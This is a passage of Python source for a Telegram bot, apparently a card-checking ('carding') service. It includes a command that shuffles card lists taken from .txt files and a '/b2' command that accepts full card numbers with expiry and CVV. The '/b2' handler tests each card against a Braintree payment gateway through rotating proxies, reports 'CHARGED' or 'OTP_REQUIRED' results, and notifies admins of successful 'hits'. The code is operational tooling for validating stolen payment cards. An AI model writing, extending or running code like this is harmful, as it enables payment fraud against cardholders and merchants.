        reply = await event.get_reply_message()
        if reply and reply.file and reply.file.name and reply.file.name.endswith('.txt'):
            await _do_shuffle(event, reply, user_id)
            return
        else:
            await event.reply(premium_emoji(
                "❌ <b>𝐑𝐞𝐩𝐥𝐲 𝐭𝐨 𝐚 .𝐭𝐱𝐭 𝐅𝐢𝐥𝐞!</b>"
            ), parse_mode='html')
            return

    await event.reply(premium_emoji(
        "🔀 <b>𝐒𝐡𝐮𝐟𝐟𝐥𝐞 𝐂𝐚𝐫𝐝𝐬</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "📝 <b>𝐒𝐞𝐧𝐝 𝐚 .𝐭𝐱𝐭 𝐟𝐢𝐥𝐞 𝐧𝐨𝐰</b>\n\n"
        "💡 <b>𝐎𝐫</b> 𝐫𝐞𝐩𝐥𝐲 𝐭𝐨 𝐚 𝐟𝐢𝐥𝐞 𝐰𝐢𝐭𝐡 <code>/shuffle</code>"
    ), parse_mode='html')

    PENDING_FILTER[user_id] = {'type': 'shuffle_waiting'}


@bot.on(events.NewMessage())
async def shuffle_file_listener(event):
    user_id = event.sender_id

    pending = PENDING_FILTER.get(user_id, {})
    if pending.get('type') != 'shuffle_waiting':
        return

    if is_banned(user_id):
        PENDING_FILTER.pop(user_id, None)
        return

    if not event.file:
        return

    if not event.file.name.endswith('.txt'):
        await event.reply(premium_emoji("❌ <b>𝐎𝐧𝐥𝐲 .𝐭𝐱𝐭 𝐅𝐢𝐥𝐞𝐬!</b>"), parse_mode='html')
        return

    PENDING_FILTER.pop(user_id, None)
    await _do_shuffle(event, event.message, user_id)


@bot.on(events.CallbackQuery(data=b"tool_shuffle"))
async def tool_shuffle_cb(event):
    user_id = event.sender_id

    if is_banned(user_id):
        await event.answer("🚫 You are banned!", alert=True)
        return

    await event.edit(premium_emoji(
        "🔀 <b>𝐒𝐡𝐮𝐟𝐟𝐥𝐞 𝐂𝐚𝐫𝐝𝐬</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "📝 <b>𝐔𝐬𝐞:</b> <code>/shuffle</code> — reply to .txt\n"
        "💡 𝐎𝐫 𝐬𝐞𝐧𝐝 𝐚 .𝐭𝐱𝐭 𝐟𝐢𝐥𝐞 𝐧𝐨𝐰\n\n"
        "🔀 𝐄𝐱𝐭𝐫𝐚𝐜𝐭𝐬 𝐚𝐥𝐥 𝐜𝐚𝐫𝐝𝐬 & 𝐬𝐡𝐮𝐟𝐟𝐥𝐞𝐬 𝐭𝐡𝐞𝐢𝐫 𝐨𝐫𝐝𝐞𝐫"
    ), buttons=[[Button.inline("𝐁𝐚𝐜𝐤", b"menu_tools", icon=5445350109862720603)]],
       parse_mode='html')

    PENDING_FILTER[user_id] = {'type': 'shuffle_waiting'}


# ═══════════════════════════════════════════════════════════════
#         🛒 VITABASE /b2 /mb2 — SINGLE + MASS
# ═══════════════════════════════════════════════════════════════

@bot.on(events.NewMessage(pattern=r'^/b2(?:\s+(.+))?$'))
async def b2_handler(event):
    user_id = event.sender_id
    sender = await event.get_sender()
    first_name = sender.first_name or "User"
    username = sender.username

    if await send_maintenance_msg(event, user_id):
        return
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 <b>𝐘𝐨𝐮 𝐀𝐫𝐞 𝐁𝐀𝐍𝐍𝐄𝐃!</b>"), parse_mode='html')
        return
    if not is_gateway_active("braintree"):
        await gateway_maintenance_reply(event, "braintree")
        return

    parts = event.text.split(maxsplit=1)
    if len(parts) < 2:
        await event.reply(premium_emoji(
            "💡 <b>𝐔𝐬𝐚𝐠𝐞:</b>\n"
            "<code>/b2 CC|MM|YY|CVV</code>\n\n"
            "🛒 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: Braintree\n"
            "💰 <b>𝐏𝐫𝐢𝐜𝐞:</b> $2.50"
        ), parse_mode='html')
        return

    raw = parts[1].strip()
    cards = extract_cc(raw)
    if not cards:
        await event.reply(premium_emoji("❌ <b>𝐈𝐧𝐯𝐚𝐥𝐢𝐝 𝐂𝐚𝐫𝐝 𝐅𝐨𝐫𝐦𝐚𝐭!</b>"), parse_mode='html')
        return

    card = cards[0]
    status_msg = await event.reply(premium_emoji(
        f"⏳ <b>𝐂𝐡𝐞𝐜𝐤𝐢𝐧𝐠...</b>\n<code>{card}</code>\n\n"
        f"🐠𝐁𝐫𝐚𝐢𝐧𝐭𝐫𝐞𝐞 · $2.50"
    ), parse_mode='html')

    proxies = load_user_proxies(user_id)
    proxy = random.choice(proxies) if proxies else None

    loop = asyncio.get_event_loop()
    result = await loop.run_in_executor(_executor, _vitabase_wrapper, card, proxy)

    msg = _build_vitabase_msg(
        card, result['took'], first_name, username,
        is_premium(user_id), result['status'], result['message'],
        result.get('bin_info', {}), "2.50"
    )
    try:
        await status_msg.edit(premium_emoji(msg), parse_mode='html')
    except Exception:
        await event.reply(premium_emoji(msg), parse_mode='html')

    if result['status'] in ('CHARGED', 'OTP_REQUIRED'):
        await notify_admins_hit(user_id, username, first_name, " Braintree 2.5$", result['status'])

# ═══════════════════════════════════════════════════════════════
#              🚀 START BOT
# ═══════════════════════════════════════════════════════════════

load_bin_cache()

if not os.path.exists(SITES_FILE):
    open(SITES_FILE, 'w').close()

print("  ✅ BOT bLaCk Is Started")

if __name__ == '__main__':
    bot.run_until_disconnected()                                                                                                    
